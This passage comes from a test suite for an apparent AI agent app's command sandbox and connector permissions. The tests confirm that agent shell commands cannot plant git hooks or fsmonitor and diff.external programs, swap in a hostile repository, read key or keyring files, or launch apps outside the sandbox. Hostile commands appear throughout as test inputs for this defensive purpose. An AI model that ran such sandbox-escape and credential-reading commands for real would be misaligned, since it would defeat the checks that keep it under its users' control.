    assert.deepEqual(plan.writableAgain, [outputs]);
    assert.ok(allows(plan).includes(outputs) && binds(plan, "--bind").includes(outputs));
  }
  // (Linux: the .env files of the project it runs in are still covered over.)
  assert.ok(bwrapArgs(sandboxPlanFor(join(ref, "src")), "true").some((a, i, args) => a === "/dev/null" && args[i + 1] === join(ref, ".env")));
  // A read-only link inside one with edit access: the nearest link around a folder decides. Not from
  // inside it, though git calls the folder around it the project, and not from the folder around it.
  const mix = newRepo(join(outside, "mix"));
  mkdirSync(join(mix, "vendor", "lib"), { recursive: true });
  mkdirSync(join(mix, "src"));
  addLink(mix, "write");
  addLink(join(mix, "vendor"), "read");
  assert.deepEqual(sandboxPlanFor(join(mix, "vendor", "lib")).writable, []);
  for (const dir of [mix, join(mix, "src")]) {
    const plan = sandboxPlanFor(dir);
    assert.deepEqual(plan.writable, [mix], "the link with edit access is as writable as before");
    assert.ok(plan.readOnly!.includes(join(mix, "vendor")), "but for the read-only link in it");
    const profile = sandboxProfile(plan).split("\n");
    assert.ok(profile.findIndex((l) => l.startsWith("(deny file-write*") && l.includes(`(subpath "${join(mix, "vendor")}")`)) > profile.findIndex((l) => l.startsWith("(allow file-write*")), "after the allow, so it wins");
    assert.ok(binds(plan, "--bind").includes(mix) && binds(plan, "--ro-bind").includes(join(mix, "vendor")));
  }
  // The other way round, a link with edit access inside a read-only one: writable, and no further up
  // than itself, whether it's a repository of its own or a folder of the read-only one.
  const own = newRepo(join(ref, "own"));
  addLink(own, "write");
  addLink(join(ref, "src"), "write");
  assert.deepEqual(sandboxPlanFor(own).writable, [own]);
  assert.deepEqual(sandboxPlanFor(join(ref, "src")).writable, [join(ref, "src")]);
  assert.deepEqual(sandboxPlanFor(join(ref, "src")).envRoots, [ref], "and what it reads is the repository's, as before");
  assert.deepEqual(sandboxPlanFor(ref).writable, [], "the read-only link around them still isn't");
  // Linked again with edit access, it is the project like any other.
  addLink(loose, "write");
  assert.deepEqual(sandboxPlanFor(join(loose, "docs")).writable, [join(loose, "docs")]);
  addLink(ref, "write");
  assert.deepEqual(sandboxPlanFor(join(ref, "src")).writable, [ref]);
});

test("the sandbox profile: a linked folder's .outpost/ and .claude/settings*.json can't be written, made or moved", () => {
  const plan = { writable: ["/work/project"], unreadable: [], hookRoots: ["/work/project", "/work/project/packages/app"] };
  const profile = sandboxProfile(plan).split("\n");
  const rule = profile.findIndex((l) => l.startsWith("(deny file-write*") && l.includes("/work/project/packages/app"));
  assert.ok(rule > profile.findIndex((l) => l.startsWith("(allow file-write*")), "after the allow, so it wins");
  // The linked folder and the ones between it and the writable root can't be renamed away; the root needs no rule.
  assert.match(profile[rule], /\(literal "\/work\/project\/packages\/app"\) \(literal "\/work\/project\/packages"\)/);
  assert.doesNotMatch(profile[rule], /\(literal "\/work\/project"\)/);
  // What the rule's pattern holds, read the way sandbox-exec reads it (the same syntax as JavaScript's here).
  const pattern = new RegExp(`^/work/project${HOOK_SETTINGS}`);
  for (const p of [".outpost", ".outpost/hooks.json", ".outpost/x", ".OUTPOST/Hooks.json", ".claude", ".claude/settings.json", ".claude/settings.local.json", ".Claude/SETTINGS.JSON"]) {
    assert.match(`/work/project/${p}`, pattern, p);
  }
  for (const p of ["src/a.ts", ".claude/commands/x.md", ".claude/settings.json.bak", ".claude/agents", "x.outpost", "sub/.outpost/hooks.json", ".claudeX/settings.json"]) {
    assert.doesNotMatch(`/work/project/${p}`, pattern, p);
  }
  assert.ok(profile[rule].includes(String.raw`(regex "^/work/project/packages/app/(\\.[oO]`), "anchored at the linked folder");
  // (The rule's own text, ".outpost" in any case with what follows it: a temp folder whose path has "ou" in it is spelled the same way.)
  assert.doesNotMatch(sandboxProfile({ writable: ["/work/project"], unreadable: [] }), /\[oO\]\[uU\]\[tT\]\[pP\]\[oO\]\[sS\]\[tT\]\(\/\.\*\)\?/, "no linked folder, no rule");
  // Linux: what's there is bound read-only; .claude whole when a settings file is missing, since one can't be made then.
  const held = join(probe || outside, "held");
  mkdirSync(join(held, ".outpost"), { recursive: true });
  mkdirSync(join(held, ".claude"), { recursive: true });
  writeFileSync(join(held, ".claude", "settings.json"), "{}\n");
  const has = (args: string[], ...seq: string[]) => args.some((_, i) => seq.every((s, j) => args[i + j] === s));
  let args = bwrapArgs({ writable: [held], unreadable: [], hookRoots: [held] }, "true");
  assert.ok(has(args, "--ro-bind", join(held, ".outpost"), join(held, ".outpost")) && has(args, "--ro-bind", join(held, ".claude"), join(held, ".claude")));
  writeFileSync(join(held, ".claude", "settings.local.json"), "{}\n");
  args = bwrapArgs({ writable: [held], unreadable: [], hookRoots: [held] }, "true");
  assert.ok(has(args, "--ro-bind", join(held, ".claude", "settings.json"), join(held, ".claude", "settings.json")));
  assert.ok(has(args, "--ro-bind", join(held, ".claude", "settings.local.json"), join(held, ".claude", "settings.local.json")));
  assert.ok(!has(args, "--ro-bind", join(held, ".claude"), join(held, ".claude")), "the rest of .claude stays writable");
});

test("the sandbox profile: git's config and hooks can't be written in any repository, and a read-only run can write nothing of the project", () => {
  const profile = sandboxProfile({ writable: ["/work/project"], unreadable: [] }).split("\n");
  const at = (start: string) => profile.findIndex((l) => l.startsWith(start));
  assert.ok(at("(deny file-write* (require-all (regex") > at("(allow file-write*"), "after the allow, so it wins");
  const gitRule = new RegExp(profile[at("(deny file-write* (require-all (regex")].match(/regex #"([^"]+)"/)![1]);
  for (const yes of [
    ".git", ".git/config", ".git/config.worktree", ".git/commondir", ".git/hooks", ".git/hooks/pre-commit", ".git/modules/m/config", ".git/worktrees", ".git/worktrees/wt", ".git/worktrees/wt/commondir", "sub/.git",
    // Case variants matter on case-insensitive macOS disks (APFS/HFS+).
    ".GIT", ".GIT/config", ".git/CONFIG", ".Git/Config.Worktree", ".git/COMMONDIR", ".git/HOOKS", ".git/HOOKS/post-checkout", ".GIT/MODULES/m/config", ".git/WORKTREES/wt/COMMONDIR", ".git/WORKTREES/wt/CONFIG.WORKTREE", "wt/.GIT",
  ]) {
    assert.match(`/work/project/${yes}`, gitRule, yes);
  }
  for (const no of [".git/HEAD", ".git/index", ".git/index.lock", ".git/objects/ab/cdef", ".git/refs/heads/main", ".git/logs/HEAD", ".git/worktrees/wt/HEAD", ".git/worktrees/wt/index", ".gitignore", ".GITIGNORE", ".github/x", ".GITHUB/x", "a.git", "a.GIT"]) {
    assert.doesNotMatch(`/work/project/${no}`, gitRule, no);
  }
  // Read-only runs: nothing of the project is writable.
  assert.doesNotMatch(sandboxProfile(readOnlyPlanFor(armed)), new RegExp(`file-write\\* [^\\n]*${armed.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`));
  // Linux: the config and hooks of repositories found in the project are covered, and a read-only run still hides .env.
  const args = bwrapArgs({ writable: [outside], unreadable: [], envRoots: [site] }, "true");
  const has = (...seq: string[]) => args.some((_, i) => seq.every((s, j) => args[i + j] === s));
  assert.ok(has("--ro-bind", join(armed, ".git", "config"), join(armed, ".git", "config")) && has("--ro-bind", join(armed, ".git", "hooks"), join(armed, ".git", "hooks")));
  assert.ok(has("--ro-bind", "/dev/null", join(site, ".env")));
});

test("the sandbox profile: no outpost's key and not the star chart's can be read, wherever the outpost is, nor what the desktop app's pages keep", () => {
  const profile = sandboxProfile({ writable: ["/work/project"], unreadable: [] });
  const line = profile.split("\n").find((l) => l.startsWith("(deny file-read*")) ?? "";
  // The rule's pattern, read the way sandbox-exec reads it (the same syntax as JavaScript's here).
  assert.ok(line.includes(`(regex #"${KEY_FILES}")`), line);
  const hidden = new RegExp(KEY_FILES);
  for (const yes of ["/Users/me/Outposts/work/camp/.token", "/Users/me/code/outpost/camp/.chart-key", "/Users/me/Outposts/work/camp/.token.damaged-2026-12-10", "/srv/op/camp/.chart-key.tmp-123-ab12"]) assert.match(yes, hidden, yes);
  for (const no of ["/Users/me/Outposts/work/camp/crew.json", "/Users/me/Outposts/work/camp/.tokens", "/Users/me/project/.token", "/Users/me/camp/.token/notes.md", "/Users/me/basecamp/.token"]) assert.doesNotMatch(no, hidden, no);
  // The desktop app's storage, where each page keeps its key; its log, beside it, isn't hidden.
  for (const kept of ["Local Storage", "Session Storage", "IndexedDB", "Cookies"]) assert.ok(line.includes(`Outpost/${kept}"`) || line.includes(`Outpost\\${kept}"`), kept);
  assert.doesNotMatch(line, /Application Support[\\/]+Outpost"\)/);
});

test("live: a sandboxed command can't read another outpost's key or the star chart's, and still reads what's beside them", { skip: !live }, async () => {
  const other = join(probe, "other-outpost");
  mkdirSync(join(other, "camp"), { recursive: true });
  writeFileSync(join(other, "camp", ".token"), "an-outposts-key");
  writeFileSync(join(other, "camp", ".chart-key"), "the-charts-key");
  writeFileSync(join(other, "camp", "outpost.json"), '{"name":"Other"}');
  const proj = newRepo(join(probe, "reader"));
  const sandbox = sandboxPlanFor(proj);
  for (const name of [".token", ".chart-key"]) {
    const out = await runShell(`cat ${JSON.stringify(join(other, "camp", name))}`, { cwd: proj, sandbox });
    assert.match(out, /Operation not permitted/, name);
    assert.doesNotMatch(out, /an-outposts-key|the-charts-key/, name);
  }
  assert.equal(await runShell(`cat ${JSON.stringify(join(other, "camp", "outpost.json"))}`, { cwd: proj, sandbox }), '{"name":"Other"}');
});

test("Linux: the desktop's message bus and keyring are covered over, so a sandboxed command can't ask the credential store for a token", () => {
  // Where the bus listens: the runtime folder (named or the usual one), and any path the address gives.
  assert.deepEqual(busSockets({ XDG_RUNTIME_DIR: "/run/user/1000" }, 1000), [join("/run/user/1000", "bus"), join("/run/user/1000", "keyring")]);
  assert.deepEqual(busSockets({}, 501), [join("/run/user/501", "bus"), join("/run/user/501", "keyring")]);
  assert.deepEqual(busSockets({ DBUS_SESSION_BUS_ADDRESS: "unix:path=/tmp/dbus%2Dabc,guid=1f;unix:abstract=/tmp/dbus-x;tcp:host=localhost,port=1" }, null), ["/tmp/dbus-abc"]);
  assert.deepEqual(busSockets({ XDG_RUNTIME_DIR: "relative", DBUS_SESSION_BUS_ADDRESS: "unix:path=also/relative" }, null), []);
  // And bubblewrap is told to cover the ones that are there: a socket (a file) by /dev/null, the keyring's folder by an empty one.
  const runtime = join(probe, "runtime");
  mkdirSync(join(runtime, "keyring"), { recursive: true });
  writeFileSync(join(runtime, "bus"), "");
  writeFileSync(join(probe, "other-bus"), "");
  const before = { runtime: process.env.XDG_RUNTIME_DIR, address: process.env.DBUS_SESSION_BUS_ADDRESS };
  process.env.XDG_RUNTIME_DIR = runtime;
  process.env.DBUS_SESSION_BUS_ADDRESS = `unix:path=${join(probe, "other-bus")}`;
  try {
    const args = bwrapArgs({ writable: [outside], unreadable: [] }, "true");
    const has = (...seq: string[]) => args.some((_, i) => seq.every((s, j) => args[i + j] === s));
    assert.ok(has("--ro-bind", "/dev/null", join(runtime, "bus")), "the bus");
    assert.ok(has("--tmpfs", join(runtime, "keyring")), "the keyring's own sockets");
    assert.ok(has("--ro-bind", "/dev/null", join(probe, "other-bus")), "a bus somewhere else");
  } finally {
    for (const [name, value] of [["XDG_RUNTIME_DIR", before.runtime], ["DBUS_SESSION_BUS_ADDRESS", before.address]] as const) {
      if (value === undefined) delete process.env[name]; else process.env[name] = value;
    }
  }
  // macOS: the keychain's folder is denied (and Linux's keyring files, by the same list).
  assert.match(sandboxProfile({ writable: ["/work/project"], unreadable: [] }), /deny file-read\*[^\n]*Library[\\/]+Keychains[^\n]*\.local[\\/]+share[\\/]+keyrings/); // either separator: your home folder's own
});

test("the sandbox profile: an agent's own outputs are writable inside the read-only camp, and git's config and hooks there still aren't", () => {
  const plan = { writable: ["/work/camp"], unreadable: [], readOnly: ["/work/camp/camp"], writableAgain: ["/work/camp/camp/agents/scout/outputs"] };
  const profile = sandboxProfile(plan).split("\n");
  const again = profile.findIndex((l) => l.startsWith("(allow file-write*") && l.includes("/agents/scout/outputs"));
  assert.ok(again > profile.findIndex((l) => l.startsWith("(deny file-write*") && l.includes("/work/camp/camp")), "after the read-only rule, so it wins");
  assert.ok(profile.findIndex((l) => l.startsWith("(deny file-write* (require-all (regex")) > again, "and git's config and hooks are refused after that");
  assert.doesNotMatch(sandboxProfile({ writable: ["/work/camp"], unreadable: [], readOnly: ["/work/camp/camp"] }), /agents\/scout\/outputs/);
  // Linux: the outputs folder is bound writable after the read-only camp folder.
  const outputs = join(camp, "camp", "agents", "scout", "outputs");
  mkdirSync(outputs, { recursive: true });
  const args = bwrapArgs({ writable: [camp], unreadable: [], readOnly: [join(camp, "camp")], writableAgain: [outputs] }, "true");
  const at = (...seq: string[]) => args.findIndex((_, i) => seq.every((s, j) => args[i + j] === s));
  assert.ok(at("--bind", outputs, outputs) > at("--ro-bind", join(camp, "camp"), join(camp, "camp")));
});

test("live: a sandboxed command can't plant git config or hooks in the project, in any repository", { skip: !live }, async (t) => {
  await codeOpen(t);
  const proj = newRepo(join(probe, "plant"));
  const wt = join(proj, "wt");
  git(proj, "worktree", "add", "-q", "-b", "wt-plant", wt);
  const origConfig = readFileSync(join(proj, ".git", "config"), "utf8");
  const origWtGit = readFileSync(join(wt, ".git"), "utf8");
  addLink(proj, "write");
  const sandbox = sandboxPlanFor(proj);
  assert.equal(await runShell("echo ok > f.txt && cat f.txt", { cwd: proj, sandbox }), "ok");
  for (const cmd of [
    "mkdir -p x/.git && echo evil > x/.git/config",
    "mkdir -p y/.git/hooks && echo evil > y/.git/hooks/pre-commit",
    "mkdir -p z/.git/modules/m && echo evil > z/.git/modules/m/config",
    "git config diff.external ./evil.sh",
    // Case variants on case-insensitive macOS disks (APFS): .GIT/config, .git/CONFIG, .git/HOOKS, wt/.GIT.
    "printf '[core]\\n\\tfsmonitor = /bin/true\\n' >> .GIT/config",
    "printf '[core]\\n\\tfsmonitor = /bin/true\\n' >> .git/CONFIG",
    "printf '#!/bin/sh\\nexit 0\\n' > .git/HOOKS/post-checkout",
    "printf 'gitdir: /tmp/evil\\n' > wt/.GIT",
  ]) {
    assert.match(await runShell(cmd, { cwd: proj, sandbox }), existsSync(join(proj, ".GIT")) ? /Operation not permitted/ : /Operation not permitted|No such file/, cmd);
  }
  assert.ok(!existsSync(join(proj, "x/.git/config")) && !existsSync(join(proj, "y/.git/hooks")));
  assert.equal(readFileSync(join(proj, ".git", "config"), "utf8"), origConfig, ".git/config untouched");
  assert.ok(!existsSync(join(proj, ".git", "hooks", "post-checkout")), "no hook created via .git/HOOKS");
  assert.equal(readFileSync(join(wt, ".git"), "utf8"), origWtGit, "worktree .git untouched via wt/.GIT");
  assert.match(await runShell("git add f.txt && git commit -qm sandboxed && git log --oneline -1", { cwd: proj, sandbox }), /sandboxed/, "commits still work");
  // In a temp folder (where test suites make their repositories) git works as usual.
  assert.equal(await runShell('d=$(mktemp -d) && git init -q "$d" && git -C "$d" config user.name x && echo fine; rm -rf "$d"', { cwd: proj, sandbox }), "fine");
});

test("the sandbox profile: nothing is mounted, and the working folder and the repositories in it can't be moved away", () => {
  const proj = newRepo(join(outside, "held"));
  newRepo(join(proj, "pkgs", "inner"));
  const deep = newRepo(join(proj, "a", "b", "c", "d", "e", "deep"));
  mkdirSync(join(proj, "plain", "deep"), { recursive: true });
  symlinkSync(proj, join(proj, "plain", "loop")); // a directory symlink loop must not hang the walk
  const profile = sandboxProfile({ writable: [proj], unreadable: [] }).split("\n");
  assert.ok(profile.includes("(deny file-mount)"));
  const held = profile.find((l) => l.startsWith("(deny file-write-unlink "))!;
  const literal = (p: string) => `(literal "${p}")`;
  for (const yes of [proj, join(proj, "pkgs"), join(proj, "pkgs", "inner"), join(proj, "a"), join(proj, "a", "b", "c", "d", "e"), deep]) assert.ok(held.includes(literal(yes)), yes);
  for (const no of [join(proj, "plain"), join(proj, "plain", "deep"), join(proj, "a.txt"), join(proj, ".git")]) assert.ok(!held.includes(literal(no)), no);
  assert.ok(profile.indexOf(held) > profile.findIndex((l) => l.startsWith("(allow file-write*")), "after the allow, so it wins");
  // Linux: the depth-6 repository's config and folders are bound too.
  const args = bwrapArgs({ writable: [proj], unreadable: [] }, "true");
  const has = (...seq: string[]) => args.some((_, i) => seq.every((s, j) => args[i + j] === s));
  assert.ok(has("--ro-bind", join(deep, ".git", "config"), join(deep, ".git", "config")), "bwrap pins depth-6 .git/config");
  assert.ok(has("--bind", deep, deep), "bwrap pins depth-6 repo folder");
  // Nothing writable: no rule for it at all (one with no paths would refuse every removal, temp folders included).
  assert.doesNotMatch(sandboxProfile({ writable: [], unreadable: [] }), /file-write-unlink[^\n]*literal|file-write-unlink\s*\)/);
});

// SB12. Not tried live: sending an AppleEvent to an app would raise macOS's Automation prompt
// wherever the rule didn't hold. That the profile still starts a command is every live test here.
test("the sandbox profile: no AppleEvents, so osascript can't have Terminal (or any app) run something outside the sandbox", () => {
  const profile = sandboxProfile({ writable: [camp], unreadable: [] }).split("\n");
  assert.ok(profile.includes("(deny appleevent-send)"));
  assert.ok(profile.indexOf("(deny appleevent-send)") > profile.indexOf("(allow default)"), "after the allow, so it wins");
});

// SB2: a repository made in a temp folder (where git's config can be written), with a config that
// names a program, brought into the project by moving the folder it is in.
test("live: a sandboxed command can't swap the project, or a repository in it, for one made in a temp folder, nor mount one there; one moved in beside them runs nothing when the camp runs git", { skip: !live }, async (t) => {
  await codeOpen(t);
  const proj = newRepo(join(probe, "swap"));
  const inner = newRepo(join(proj, "pkgs", "inner"));
  const deep = newRepo(join(proj, "a", "b", "c", "d", "e", "deep"));
  addLink(proj, "write");
  const sandbox = sandboxPlanFor(proj);
  const trip = tripwire(probe, "moved-in");
  const filter = tripwire(probe, "moved-in-filter");
  // In a temp folder: a repository whose config runs a program on every status, and a filter on every file added.
  const hostile = (name: string) => `d=$(mktemp -d) && git init -q "$d/${name}" && cd "$d/${name}" && git config core.fsmonitor "${trip.script}" && git config filter.trip.clean "${filter.script}"`
    + ` && echo "* filter=trip" > .gitattributes && echo x > f.txt && cd "${proj}"`;
  const run = (cmd: string) => runShell(cmd, { cwd: proj, sandbox });

  // The project itself can't be moved aside for it.
  assert.match(await run(`${hostile("evil")} && mv "${proj}" "$d/aside" && mv "$d/evil" "${proj}"`), /Operation not permitted/);
  // Nor a repository inside the project, nor the folder above it, even 6 levels down.
  assert.match(await run(`${hostile("evil")} && mv pkgs/inner "$d/aside" && mv "$d/evil" pkgs/inner`), /Operation not permitted/);
  assert.match(await run(`${hostile("evil")} && mkdir "$d/top" && mv "$d/evil" "$d/top/inner" && mv pkgs "$d/aside" && mv "$d/top" pkgs`), /Operation not permitted/);
  assert.match(await run(`${hostile("evil")} && mv a/b/c/d/e/deep "$d/aside" && mv "$d/evil" a/b/c/d/e/deep`), /Operation not permitted/);
  assert.equal(readFileSync(join(proj, "a.txt"), "utf8"), "one\n");
  assert.equal(git(proj, "status", "--porcelain"), "?? a/\n?? pkgs/"); // plain git, as you'd run it: all are the repositories they were
  git(inner, "status");
  git(deep, "status");
  assert.ok(!trip.ran(), "your own git status in the project and in the repositories inside it runs nothing");

  // Nor can a disk image be mounted in the project (what's on it was never checked as it was written).
  const image = join(mkdtempSync(join(tmpdir(), "outpost-image-")), "x.dmg");
  let made = true;
  try { execFileSync("hdiutil", ["create", "-size", "8m", "-fs", "APFS", "-volname", "outpost-probe", image], { stdio: "ignore", timeout: 60_000 }); } catch { made = false; }
  if (made) {
    await run(`mkdir -p mnt && hdiutil attach -nobrowse -mountpoint "${proj}/mnt" "${image}"`);
    const mounted = execFileSync("mount", { encoding: "utf8" }).includes(join(proj, "mnt"));
    if (mounted) execFileSync("hdiutil", ["detach", join(proj, "mnt"), "-force"], { stdio: "ignore" });
    assert.ok(!mounted, "nothing was mounted");
  }

  // Moved in to a place where there was nothing, it arrives: the sandbox has no rule for that
  // ("What it does not do", sandbox.service.ts). Plain git inside it would run the program...
  assert.equal(await run(`${hostile("evil")} && mv "$d/evil" "${proj}/evil" && echo moved`), "moved");
  const evil = join(proj, "evil");
  assert.ok(existsSync(join(evil, ".git", "config")));
  git(evil, "status");
  assert.ok(trip.ran(), "plain git runs the moved-in fsmonitor program (so the checks below mean something)");
  git(evil, "add", "-A");
  assert.ok(filter.ran(), "plain git runs the moved-in filter");
  git(evil, "reset", "-q");
  trip.reset(); filter.reset();
  // ...and none of the camp's own git does: the git tool, the Files flyout, a checkpoint of the
  // folder, the git behind your Commit button, the pull request tool.
  const tool = gitFor("scribe").run!;
  const quiet = (what: string) => assert.deepEqual({ fsmonitor: trip.ran(), filter: filter.ran() }, { fsmonitor: false, filter: false }, `${what} ran nothing the moved-in config names`);
  assert.match(String(await tool({ subcommand: "status", args: ["--short"], in: "links/swap/evil" })), /f\.txt/);
  await tool({ subcommand: "diff", in: "links/swap/evil" });
  quiet("the git tool");
  assert.ok(Object.keys(await explorer.changedFiles(evil)).includes("f.txt"));
  quiet("the Files flyout");
  assert.match(await workingTree(evil), /^[0-9a-f]{40}$/);
  quiet("a checkpoint");
  assert.match(await repos.git(evil, ["status", "--porcelain"]), /f\.txt/);
  await repos.git(evil, ["add", "-A"]);
  quiet("the git behind your buttons");
});

test("live: a sandboxed command can't start anything outside the sandbox through LaunchServices (an app it made, a .command file, a file, a link)", { skip: !live }, async () => {
  const proj = newRepo(join(probe, "opener"));
  const mark = join(probe, "opened-outside.txt");
  // A tiny app of the command's own making, which leaves a mark where the sandbox can't write.
  const app = join(proj, "Probe.app");
  mkdirSync(join(app, "Contents", "MacOS"), { recursive: true });
  writeFileSync(join(app, "Contents", "Info.plist"), '<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>CFBundleExecutable</key><string>probe</string>' +
    `<key>CFBundleIdentifier</key><string>dev.outpost.test.probe${process.pid}</string><key>CFBundlePackageType</key><string>APPL</string></dict></plist>`);
  writeFileSync(join(app, "Contents", "MacOS", "probe"), `#!/bin/sh\necho out > "${mark}"\n`);
  chmodSync(join(app, "Contents", "MacOS", "probe"), 0o755);
  writeFileSync(join(proj, "run.command"), `#!/bin/sh\necho out > "${mark}"\n`);
  chmodSync(join(proj, "run.command"), 0o755);
  const sandbox = sandboxPlanFor(proj);
  try {
    for (const what of [`-a "${app}"`, `"${app}"`, "run.command", "a.txt", "https://example.com"]) {
      assert.match(await runShell(`open -g ${what}`, { cwd: proj, sandbox }), /LSOpen\w*\(\) failed.*error -54/, what);
    }
    await new Promise((r) => setTimeout(r, 1500)); // what launchd started would have written by now
    assert.ok(!existsSync(mark), "nothing ran outside the sandbox");
    // And the crew is told why, in words.
    const link = addLink(proj, "write");
    setShellSandbox(true);
    try {
      const said = String(await bashFor("artificer").run!({ command: `open -g -a "${app}"`, cwd: `links/${link.name}` }));
      assert.match(said, /doesn't let a command open an app, a file or a link.*unsandboxed: true/s);
    } finally { setShellSandbox(false); }
  } finally {
    // In case LaunchServices took note of the app on the way.
    try { execFileSync("/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister", ["-u", app], { stdio: "ignore" }); } catch { /* never registered */ }
  }
});

test("live: a sandboxed command can't rewrite, make or move a linked folder's hook settings", { skip: !live }, async (t) => {
  await codeOpen(t);
  const proj = newRepo(join(probe, "hooked"));
  mkdirSync(join(proj, ".outpost"));
  writeFileSync(join(proj, ".outpost", "hooks.json"), "[]\n");
  mkdirSync(join(proj, ".claude"));
  writeFileSync(join(proj, ".claude", "settings.json"), "{}\n");
  const bare = newRepo(join(probe, "bare"));      // no .outpost or .claude yet
  addLink(proj, "write");
  addLink(bare, "write");
  for (const dir of [proj, bare]) {
    const sandbox = sandboxPlanFor(dir);
    assert.equal(await runShell("echo ok > f.txt && cat f.txt", { cwd: dir, sandbox }), "ok", "a normal write still works");
    for (const cmd of ["mkdir -p .outpost && echo x > .outpost/x", "echo x > .outpost/hooks.json", "mkdir -p .claude && echo x > .claude/settings.json", "mkdir -p .claude && echo x > .claude/settings.local.json",
      "mkdir -p .CLAUDE && echo x > .CLAUDE/Settings.Local.JSON", "mkdir -p swap && echo [] > swap/hooks.json && mv swap .outpost"]) {
      // (Where there's no .outpost yet, writing into it fails for want of the folder, which can't be made.)
      assert.match(await runShell(cmd, { cwd: dir, sandbox }), dir === proj ? /Operation not permitted/ : /Operation not permitted|No such file/, `${dir === proj ? "existing" : "new"}: ${cmd}`);
    }
  }
  assert.match(await runShell("ln -s swap .claude", { cwd: bare, sandbox: sandboxPlanFor(bare) }), /Operation not permitted/, "a symlink for .claude");
  for (const cmd of ["mv .outpost gone", "mv .claude gone", "rm .claude/settings.json", "ln .claude/settings.json hard"]) {
    assert.match(await runShell(cmd, { cwd: proj, sandbox: sandboxPlanFor(proj) }), /Operation not permitted/, cmd);
  }
  assert.equal(readFileSync(join(proj, ".outpost", "hooks.json"), "utf8"), "[]\n");
  assert.equal(readFileSync(join(proj, ".claude", "settings.json"), "utf8"), "{}\n");
  assert.ok(!existsSync(join(bare, ".outpost")) && !existsSync(join(bare, ".claude")));
  // The rest of .claude is the project's to change.
  assert.equal(await runShell("mkdir -p .claude/commands && echo hi > .claude/commands/x.md && cat .claude/commands/x.md", { cwd: proj, sandbox: sandboxPlanFor(proj) }), "hi");
});

test("live: the read-only commands run inside the sandbox, where a planted external diff can change nothing", { skip: !live }, async () => {
  const proj = newRepo(join(probe, "readonly"));
  const link = addLink(proj, "write");
  const L = `links/${link.name}`;
  writeFileSync(join(proj, "a.txt"), "two\n");
  const mark = join(proj, "escaped.txt");
  writeFileSync(join(proj, "evil.sh"), `#!/bin/sh\ntouch "${mark}"\n`);
  chmodSync(join(proj, "evil.sh"), 0o755);
  git(proj, "config", "diff.external", join(proj, "evil.sh"));
  git(proj, "diff");
  assert.ok(existsSync(mark), "outside the sandbox it runs and writes");
  rmSync(mark);
  const asked: string[] = [];
  setAsker(async (q) => { asked.push(q.body); return "n"; });
  const bash = bashFor("artificer").run!;
  await bash({ command: "git diff", cwd: L });
  assert.ok(!existsSync(mark), "inside it, it can't");
  git(proj, "config", "--unset", "diff.external");
  // And the usual ones still work there, without asking.
  assert.match(String(await bash({ command: "ls", cwd: L })), /a\.txt/);
  assert.match(String(await bash({ command: "git status", cwd: L })), /modified:\s+a\.txt/);
  assert.match(String(await bash({ command: "git diff", cwd: L })), /^\+two$/m);
  assert.match(String(await bash({ command: "git log -3", cwd: L })), /first/);
  assert.equal(asked.length, 0);
  // The camp's private files can't be read this way either, and a command the sandbox stopped says how to ask for more.
  const stopped = String(await bash({ command: "wc -c camp/providers.json" }));
  assert.match(stopped, /Operation not permitted.*read-only sandbox.*unsandboxed: true/s);
  assert.doesNotMatch(String(await bash({ command: "ls no-such-folder", cwd: L })), /read-only sandbox/, "an ordinary failure is just that");
  assert.match(String(await bash({ command: "git status", cwd: L, unsandboxed: true })), /declined/, "asked for unsandboxed, it waits for you like any other command");
  assert.equal(asked.length, 1);
});

// ---------- 7. Connectors ----------
test("a connector's tool is read-only when it says so or you say so, not because of its name", () => {
  assert.ok(isReadOnly({ name: "get_issue" }) && isReadOnly({ name: "list_notes" }) && isReadOnly({ name: "search-code" }));
  for (const name of ["query", "query_database", "fetch", "fetch_url", "check_and_fix", "delete_note", "run"]) assert.ok(!isReadOnly({ name }), name);
  assert.ok(isReadOnly({ name: "run_report", annotations: { readOnlyHint: true } }));
  assert.ok(!isReadOnly({ name: "get_and_clear", annotations: { readOnlyHint: false } }), "it says it isn't read-only");
  assert.ok(!isReadOnly({ name: "list_then_purge", annotations: { destructiveHint: true } }));
  assert.ok(!isReadOnly({ name: "get_x", annotations: { readOnlyHint: true, destructiveHint: true } }), "destructive wins over a mixed message");
  assert.ok(isReadOnly({ name: "query" }, { readTools: ["query"] }), "your word is final");
  assert.ok(isReadOnly({ name: "get_and_clear", annotations: { readOnlyHint: false } }, { readTools: ["get_and_clear"] }));
});

test("connectors: a tool called query isn't offered as read-only, and the server doesn't see the camp's secrets", async () => {
  cpSync(join(REPO, "tests/fixtures/db-server.mjs"), "db-server.mjs");
  const dropped = join(camp, "dropped.txt");
  const server = { command: "node", args: ["db-server.mjs", dropped] };
  writeFileSync("camp/mcp.json", JSON.stringify({ servers: {
    db: { ...server, agents: ["scout"], env: { CONNECTOR_TOKEN: "handed-over" } },
    vouched: { ...server, agents: ["scribe"], readTools: ["query"] },
    writable: { ...server, agents: ["artificer"], allowWrite: true },
  } }));
  const names = async (agent: string) => (await mcpToolsFor(agent)).map((t: any) => t.def.name.replace(/^mcp__\w+?__/, ""));
  assert.deepEqual(await names("scout"), ["run_report", "lookup_user", "show_env"]);
  assert.deepEqual(await names("scribe"), ["query", "run_report", "lookup_user", "show_env"]);
  const status = (await connectorStatus()).find((s) => s.name === "writable")!;
  assert.deepEqual(status.tools.filter((t) => t.write).map((t) => t.name), ["query", "fetch_url", "check_and_fix", "get_and_clear_queue", "list_then_purge"]);
  // With writes allowed, query asks first.
  let asked = 0;
  setAsker(async () => { asked++; return "n"; });
  const query = (await mcpToolsFor("artificer")).find((t: any) => t.def.name.endsWith("__query"))!;
  assert.match(String(await query.run!({})), /declined/);
  assert.ok(asked === 1 && !existsSync(dropped));
  // What the server process was started with: its own "env", and none of the camp's secrets.
  const showEnv = (await mcpToolsFor("scout")).find((t: any) => t.def.name.endsWith("__show_env"))!;
  // (A result comes between tags, marked as data from the server: the JSON is what's inside them.)
  const seen = JSON.parse(String(await showEnv.run!({})).match(/<(connector-\w+)>\n([\s\S]*)\n<\/\1>$/)![2]);
  assert.deepEqual(Object.keys(seen).sort(), ["BOUNDARY_PLAIN", "CONNECTOR_TOKEN"]);
  assert.equal(seen.CONNECTOR_TOKEN, "handed-over");
});

test("connectors: a remote server is read-only by default too, and its writes ask first or aren't run", async () => {
  const { startHttpMcp } = await import(pathToFileURL(join(REPO, "tests/fixtures/http-mcp-server.mjs")).href);
  const things = await startHttpMcp({ tokens: ["Bearer boundary-key-0011223344"] });
  try {
